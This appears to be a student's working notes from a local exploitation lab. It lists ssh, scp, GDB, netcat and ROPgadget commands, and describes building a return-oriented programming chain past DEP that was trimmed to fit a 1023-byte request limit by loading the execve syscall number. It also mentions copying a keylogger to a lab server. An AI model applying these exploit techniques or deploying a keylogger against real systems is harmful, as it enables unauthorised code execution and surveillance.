#### Usefull Commands

## Connect to Server
- ssh -p 2223 osboxes@127.0.0.1

## Copy keylogger
- scp -P 2223 keylogger student@192.168.56.1:/home/student/server/server_data/keylog


## Start python environment
- source venv/bin/activate
- python3 scenario_1/sc1.py

## GDB
- gdb -q -p "$PID"
- info proc mappings
- set pagination off
- break *0x402720
- continue
- p/x $rbp
- info registers rbp rsp

## Normal message
- printf 'GET /data.txt HTTP/1.1\r\n\r\n' | nc 10.0.2.15 8080

## ROPChain
- ROPgadget --binary server_sc2 --ropchain

## Data Execution Prevention
DEP blocks executing injected stack shellcode, the intended approach is a return-oriented programming (ROP) attack.

## Problems
- The ROP chain reached the server, but it is too large
- The server limits requests to 1023 bytes
- Cause repeated inc rax

- Solution: pop rax , put 59